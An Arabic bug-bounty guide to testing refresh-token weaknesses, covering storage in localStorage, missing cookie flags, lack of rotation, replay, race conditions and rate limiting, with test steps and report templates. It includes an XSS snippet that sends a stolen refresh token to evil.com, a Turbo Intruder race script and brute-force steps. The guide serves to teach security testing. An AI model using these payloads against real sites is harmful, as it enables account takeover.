> 🧭 **Obsidian Navigation**: [[README|🏠 الرئيسية]] / [[03-authentication-workflow/README|🔐 المصادقة والجلسات]] / [[03-authentication-workflow/05-oauth-sso-and-jwt/README|📁 05-oauth-sso-and-jwt]]

---

## الدليل العملي لصيد ثغرات Refresh Tokens خطوة بخطوة

Refresh tokens هي المفتاح الذهبي للهاكرز. إذا كان Access Token يمنح وصولاً مؤقتاً (15-60 دقيقة)، فإن Refresh Token يسمح بتجديد هذا الوصول إلى الأبد. هذه الثغرات غالباً ما تكون حرجة لأنها تسمح بالبقاء في حساب الضحية حتى بعد تغيير كلمة المرور!

---

### **1. Refresh Token في localStorage (XSS يسرقه)**

#### ما الذي يحدث؟
هذه من أخطر الثغرات وأكثرها شيوعاً. `localStorage` يمكن الوصول إليه عبر أي JavaScript. أي ثغرة XSS في الموقع تسرق الـ Refresh Token، والمهاجم يستخدمه لتجديد الوصول للأبد .

#### مثال حقيقي من HAXcms (CVE-2026-22704):
في نظام HAXcms، اكتشف باحثون سلسلة هجوم كاملة:
1. المهاجم يرفع ملف HTML خبيث
2. المسؤول يفتح الملف (وهو مسجل الدخول)
3. المتصفح يرسل `haxcms_refresh_token` كوكيز تلقائياً
4. الخادم يعيد JWT جديد في الاستجابة
5. JavaScript في الملف الخبيث يسرق الـ JWT ويرسله للمهاجم
6. المهاجم يسيطر على حساب المسؤول بالكامل 

#### في المتصفح:
1. افتح Developer Tools → Application → Local Storage
2. ابحث عن `refresh_token` أو `refreshToken`
3. إذا وجدت، جرب في Console:
```javascript
alert(localStorage.getItem('refresh_token'))
```
4. إذا ظهر الـ Refresh Token، أي XSS يسرقه فوراً

#### مثال على هجوم XSS لسرقة Refresh Token:
```html
<script>
fetch('https://evil.com/steal?token=' + localStorage.getItem('refresh_token'))
</script>
```

#### كيف تكتب تقريراً:
```
**الثغرة:** Refresh Token مخزن في localStorage (قابل للسرقة بـ XSS)

**الخطوات:**
1. سجل دخولك وافتح Developer Tools → Application → Local Storage
2. لاحظ وجود `refresh_token` بقيمة `xxxxx`
3. في Console، نفذ: `alert(localStorage.getItem('refresh_token'))` وظهرت القيمة
4. أي ثغرة XSS في الموقع يمكنها سرقة هذا التوكن واستخدامه لتجديد الوصول

**التأثير:** سرقة Refresh Token تؤدي لاختطاف كامل للحساب (Account Takeover) لأن المهاجم يمكنه تجديد الوصول للأبد
```


### **2. Refresh Token بدون HttpOnly**

#### ما الذي يحدث؟
علامة `HttpOnly` تمنع JavaScript من قراءة الكوكيز. إذا كان Refresh Token في كوكيز بدون HttpOnly، أي XSS يسرقه .

#### في المتصفح:
1. افتح Developer Tools → Application → Cookies
2. ابحث عن كوكيز باسم `refresh_token` أو `refreshToken`
3. افحص عمود `HttpOnly` - إذا كان "false"، هذه ثغرة

#### كيف تختبر السرقة:
```javascript
// إذا نفذت هذا في Console ورأيت الكوكيز، HttpOnly غير مفعل
alert(document.cookie)
```

#### الحل في الكود الخلفي:
```javascript
// Node.js مثال
res.cookie('refreshToken', refreshToken, { 
  httpOnly: true,  // يمنع الوصول عبر JavaScript
  secure: true,    // HTTPS فقط
  sameSite: 'Strict' 
});
```


### **3. Refresh Token بدون Secure**

#### ما الذي يحدث؟
علامة `Secure` تمنع إرسال الكوكيز عبر HTTP غير مشفر. بدونها، يمكن اعتراض Refresh Token في شبكات Wi-Fi العامة .

#### في المتصفح:
1. Application → Cookies
2. افحص عمود `Secure` لكوكيز Refresh Token
3. إذا كان "false"، هذه ثغرة

#### كيف تختبر:
1. سجل دخولك عبر HTTPS
2. حاول الوصول لنفس الموقع عبر HTTP (غيّر https:// إلى http://)
3. إذا تم إرسال Refresh Token، `Secure` غير مفعل


### **4. Refresh Token لا ينتهي صلاحيته أبداً**

#### ما الذي يحدث؟
Refresh tokens يجب أن تكون طويلة العمر (أيام أو أسابيع)، لكن ليس إلى الأبد. إذا لم تُضبط صلاحية، يمكن للمهاجم استخدامها للأبد .

#### في Burp Suite:
1. سجل دخولك واحصل على Refresh Token
2. انتظر فترة طويلة (حسب سياسة التطبيق)
3. استخدم نفس Refresh Token في طلب `/refresh`
4. إذا نجح، هذه ثغرة


### **5. Refresh Token يمكن إعادة استخدامه (No Rotation)**

#### ما هو Refresh Token Rotation؟
Token rotation تعني أن كل مرة تستخدم فيها Refresh Token للحصول على Access Token جديد، تحصل أيضاً على **Refresh Token جديد**، ويُبطل القديم .

#### مثال حقيقي من OAuth Race Conditions (2015):
باحث اكتشف أن 21 من 27 مزود OAuth كانوا يعانون من ثغرات Race Condition في معالجة Refresh Tokens. المهاجم يمكنه إرسال 20 طلباً متوازياً لنفس Refresh Token، والحصول على 20 زوجاً جديداً من Access و Refresh Tokens. هذا يؤدي إلى **نمو هائل في عدد التوكنات** ويجعل من المستحيل على الضحية إبطال الوصول .

#### في Burp Suite مع Turbo Intruder:
1. سجل دخولك واحصل على Refresh Token
2. اعترض طلب `/refresh`
3. أرسل الطلب إلى Turbo Intruder
4. استخدم هذا السكربت لإرسال 20 طلباً متوازياً:
```python
def queueRequests(target, wordlists):
    engine = RequestEngine(endpoint=target.endpoint,
                           concurrentConnections=20,
                           requestsPerConnection=100,
                           pipeline=False)
    
    for i in range(20):
        engine.queue(target.req)
```
5. افحص الاستجابات - إذا حصلت على أكثر من Access Token جديد، هذه ثغرة

#### مثال حقيقي من Keycloak (CVE-2026-1035):
في Keycloak، كان هناك ثغرة في تنفيذ **strict rotation** حيث لم يكن التحديث ذرياً (atomic)، مما سمح بإرسال طلبات متوازية وإصدار عدة Access Tokens من نفس Refresh Token .


### **6. Refresh Token صالح بعد استخدامه (Replay)**

#### ما الذي يحدث؟
حتى مع rotation، بعض الأنظمة تسمح باستخدام Refresh Token القديم لفترة سماح (grace period) . إذا كانت هذه الفترة طويلة جداً، يمكن للمهاجم إعادة استخدام التوكن المسروق.

#### كيف تختبر:
1. سجل دخولك واحصل على Refresh Token (RT1)
2. استخدم RT1 في طلب `/refresh` - تحصل على RT2 و AT2
3. استخدم RT1 مرة أخرى (نفس التوكن القديم)
4. إذا نجح وحصلت على Access Token جديد، هذه ثغرة


### **7. Refresh Token مرتبط بعدة Access Tokens**

#### ما الذي يحدث؟
في التصميم الجيد، كل Access Token يجب أن يكون مرتبطاً بـ Refresh Token محدد. إذا كان Refresh Token يمكنه إصدار عدة Access Tokens نشطة في نفس الوقت، هذا يعني أن إبطال Refresh Token لا يبطل كل الجلسات.

#### كيف تختبر:
1. سجل دخولك واحصل على RT1
2. استخدم RT1 للحصول على Access Token AT1
3. استخدم RT1 مرة أخرى للحصول على AT2 (دون استخدام rotation)
4. اختبر صلاحية AT1 و AT2 - إذا كان كلاهما صالحاً، هذه ثغرة


### **8. Refresh Token يمكن استخدامه من أي IP**

#### ما الذي يحدث؟
بعض التطبيقات تربط Refresh Token بعنوان IP. إذا كان هذا الربط غير مفعل، يمكن للمهاجم استخدام التوكن المسروق من أي مكان .

#### كيف تختبر:
1. سجل دخولك من IP (أ) واحصل على Refresh Token
2. استخدم VPN أو Proxy لتغيير IP إلى (ب)
3. استخدم نفس Refresh Token في طلب `/refresh` من IP الجديد
4. إذا نجح، الربط بـ IP غير مفعل


### **9. Refresh Token يمكن استخدامه من أي جهاز**

نفس المبدأ، إذا كان Refresh Token غير مرتبط بـ `User-Agent` أو Device Fingerprint، يمكن استخدامه من أي جهاز آخر.


### **10. نقطة `/refresh` بدون Rate Limiting**

#### ما الذي يحدث؟
هجوم القوة الغاشمة (Brute Force) على Refresh Tokens قد يكون ممكناً إذا لم يكن هناك Rate Limiting.

#### في Burp Intruder:
1. اعترض طلب `/refresh`
2. أرسله إلى Intruder مع وضع Payload على `refresh_token`
3. استخدم قائمة من 1000 Refresh Token مخمن
4. إذا لم يتم حظرك بعد 100 محاولة، Rate Limiting غير مفعل


### **11. نقطة `/refresh` تقبل Refresh Token منتهي الصلاحية**

#### كيف تختبر:
1. سجل دخولك واحصل على Refresh Token
2. انتظر حتى انتهاء صلاحيته (حسب سياسة التطبيق)
3. استخدم نفس Refresh Token في طلب `/refresh`
4. إذا نجح (200 OK) وحصلت على Access Token جديد، هذه ثغرة


### **12. نقطة `/refresh` تعيد نفس Refresh Token القديم**

#### ما الذي يحدث؟
في التصميم الجيد، كل طلب `/refresh` يجب أن يعيد **Refresh Token جديد** ويبطل القديم . إذا كان يعيد نفس التوكن، يمكن استخدامه للأبد.

#### مثال من ServiceNow:
في ServiceNow Yokohama release، أضافوا خيار "Extend Refresh Token Expiry" للتعامل مع مقدمي الخدمة الذين يستخدمون rolling expiration. هذا يعني أن بعض مقدمي الخدمة يمددون صلاحية التوكن القديم بدلاً من إصدار توكن جديد .

#### كيف تختبر:
1. سجل دخولك واحصل على Refresh Token RT1
2. استخدم RT1 في طلب `/refresh`
3. سجل الاستجابة - هل حصلت على RT2 جديد أم نفس RT1؟
4. استخدم RT1 مرة أخرى - إذا قبل النظام، هذه ثغرة


### **قائمة مرجعية سريعة للاختبار**

| الثغرة | الاختبار السريع |
|--------|-----------------|
| Refresh Token في localStorage | افحص Application → Local Storage |
| HttpOnly مفقود | افحص Application → Cookies → HttpOnly |
| Secure مفقود | افحص Application → Cookies → Secure |
| لا ينتهي أبداً | استخدم نفس التوكن بعد أسبوع |
| No Rotation | استخدم نفس التوكن مرتين |
| Replay Attack | استخدم التوكن القديم بعد الحصول على جديد |
| عدة Access Tokens | جرب إصدار عدة Access Tokens من نفس Refresh Token |
| IP غير مرتبط | غيّر IP واستخدم نفس التوكن |
| Rate Limiting مفقود | أرسل 100 طلب متوازي |
| يقبل منتهي الصلاحية | استخدم توكن منتهي الصلاحية |
| يعيد نفس التوكن القديم | راقب الاستجابة - هل يعيد نفس القيمة؟ |


### **المراجع المهمة من التقارير الحقيقية**

| CVE/Report | المشكلة |
|------------|---------|
| **CVE-2026-22704** | HAXcms - XSS + Refresh Token سرقة  |
| **CVE-2026-1035** | Keycloak - Race Condition في refresh token rotation  |
| **HackerOne #55140** | OAuth Race Conditions - 21/27 مزود يعانون من الثغرة  |
| **CVE-2024-5213** | anything-llm - تسريب توكنات في الاستجابة |


### **الخلاصة النهائية**

Refresh tokens هي **الهدف الأكثر قيمة** في أي تطبيق لأنها تسمح بالوصول الدائم. ركز على:

1. **مكان التخزين** (localStorage = XSS risk) 
2. **التحقق من HttpOnly و Secure** 
3. **اختبار Rotation** (هل يبطل القديم بعد الاستخدام؟) 
4. **اختبار Race Conditions** (إرسال طلبات متوازية) 

هذه الثغرات غالباً ما تكون **حرجة (Critical)** وتستحق مكافآت عالية لأنها تؤدي إلى اختطاف كامل للحساب (Account Takeover).